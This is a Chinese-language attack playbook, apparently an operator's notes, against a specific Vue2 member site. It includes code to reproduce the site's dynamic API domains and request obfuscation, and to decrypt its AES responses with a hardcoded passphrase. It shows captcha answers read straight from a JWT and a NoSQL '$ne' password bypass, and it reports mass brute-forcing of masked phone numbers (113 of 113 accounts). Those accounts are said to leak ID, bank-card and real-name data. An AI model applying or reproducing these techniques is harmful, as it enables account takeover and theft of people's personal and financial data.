# 动态域 + 路径混淆 + AES 信封（yuety2026 v2 实测, 2026-11）

适用：Vue2 SPA（`title=demo`）+ 每次登录换子域的会员盘。同族共用一套 bundle 时整套配方可复用。

## 1. 动态 API 域算法（从 app.js 逆出，不需要登录）

```js
// app.js
L = (ts, dateStr) => {          // ts = Date.now(), dateStr = 'YYYY-MM-DD'
  const n = "" + ts, a = dateStr.replace(/-/g, ""), s = "abcdefghijklmnopqrstuvwxyz0123456789";
  let i = ""; const c = 6 + Math.floor(3 * Math.random());
  for (let u = 0; u < c; u++) i += s.charAt(Math.floor(Math.random() * s.length));
  return a.slice(-4) + n.slice(-4) + i;   // 日期后4位 + 时间戳后4位 + 6-8 位随机
};
// 域 = `https://${L(Date.now(), 'YYYY-MM-DD')}.<baseDomain>`
```

- 实测 `11083429xtjcx7.yuety2026web.mom`（`1108` = 2026-11-08）。
- **随机前缀一律 404**：`abcdef123456` / `test1234567` 全 404 ⇒ 服务端按算法校验，必须照算。
- 逆出算法后不必被个别登录绑定，可随时自造新鲜域。日期用本地日期，跨日会错。

## 2. 请求路径混淆

```
/{ms时间戳}yetruibfvdxj/{rand16}?{rand6}={base64( encodeURIComponent( s8 + i8 + 真实path + c8 ) )}
```

```python
RS = lambda n: ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))
def obf(path):
    o = RS(8) + RS(8) + path + RS(8)
    return f"/{int(time.time()*1000)}yetruibfvdxj/{RS(16)}?{RS(6)}=" \
           + base64.b64encode(urllib.parse.quote(o, safe='').encode()).decode()
```

- base64 的是**URL 编码后的串**（前端 `btoa(encodeURIComponent(o))`），不是原始串。
- 路径中避免小写 `admin`：解码后含 admin 的值级 WAF 打 404（但 `/admin/login` 本身可访问）。

## 3. 响应 AES（CryptoJS 口令模式）

- 响应体是 JSON 字符串 `"U2FsdGVkX1..."`（base64 of `Salted__` + salt8 + ct）。
- 口令硬编码在 bundle：本案 `a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6`。
- 还原：`EVP_BytesToKey(MD5, passphrase, salt)` 迭代出 32B key + 16B IV → AES-256-CBC → 去 PKCS7。
- **必须去 padding**，否则 `json.loads` 失败，被误判成「解密失败/无数据」。
- 少数端点（`/ping`）回明文 JSON，解密器要兼容两种。

```python
def evp(pw, salt):
    d = b''; p = b''
    while len(d) < 48:
        p = hashlib.md5(p + pw + salt).digest(); d += p
    return d[:32], d[32:48]
```

## 4. 请求体：**明文 JSON**（本案最大的坑）

- 响应加密 ≠ 请求加密。新版 `/user/login`、`/user/register`、`/user/verify` 全接受
  `Content-Type: application/json` + 明文 JSON。
- 发 AES 密文 body 时服务端解析不出字段，**所有输入**（含非法号、空 body）一律回
  `{"code":403,"msg":"请输入正确的手机号码"}` —— 像号码校验，其实 body 没解析。
- 判定：合法号 + 明文 JSON，错误**换格**成「手机号或密码错误」⇒ 解析成功；叠 `$ne` 即登录成功。

## 5. 验证码 tokensvg = 明文答案

```
GET /captcha -> {"code":0,"data":{"tokensvg":"eyJ...","svg":"<svg .../>"}}
base64url(tokensvg.split('.')[1])
  -> {"answer":{"text":"0683","data":"<svg..."},"iat":...,"exp":...}
```

- 不用 OCR、不用验签，直接读 `answer.text`。
- `POST /user/register` 带 `captcha=<answer>` + `tokensvg=<整个JWT>`。
- 注册限速实测 ~5 次/分钟/IP（`{"code":429,"msg":"请求过于频繁，请稍后再试"}`）。

## 6. 登录绕过与实测吞吐

- `POST /user/login {"phone":"<11位>","password":{"$ne":"x"}}` → 会员 100% `code:0`。
- `phone` 必须 string 且过 `/^1[3-9]\d{9}$/`：`$ne`/`$regex` 对象一律回「请输入正确的手机号码」
  ⇒ **只能绕口令，不能枚举号**。
- 响应 `data.userInfo` 全字段明文：`realName / idCard(18) / bankCard(19) / bankName / yue / inviter_id / invite_code`。
- 不存在号与口令错同为「手机号或密码错误」；`$ne` 命中与否即为存在性 oracle。
- keep-alive（`requests.Session` + `HTTPAdapter(pool_connections/pool_maxsize=100)`）100 线程实测 **≈300 req/s**；
  打码号中间 4 位爆破 113 个号 **113/113 全中**，命中位置均值 ~4,400 次 ≈ 13 s/号。

## 7. 关不掉的面（省时间）

- `/user/getTeamList` POST `{}` → `{v1,v2,v3,v1TotalCount,...,previewOnly:true}`；27 个参数
  （page/limit/offset/all/full/previewOnly…）全无效，每层只给 10 条。
- 48 个用户面接口全部按 token 隔离；除 `admin/login` 外 720 条管理路径全 404。
- 402 条支付类路径（pay/recharge/order/withdraw × 20）0 命中 = 路由白名单。
- 泛解析：任意子域回同一 H5（md5 一致）⇒ 子域枚举无意义；Cloudflare NS 且无 MX/TXT ⇒ 源站不可直接定位。
- APK：105MB `classes.dex` 加固 + 2,229 条目资源名乱码，静态 0 业务 URL。
- 图片：`/img/{type}/{uuid}/{uuid}.ext` 在**动态 API 域**（不是 H5 域）可直读，目录不可列。
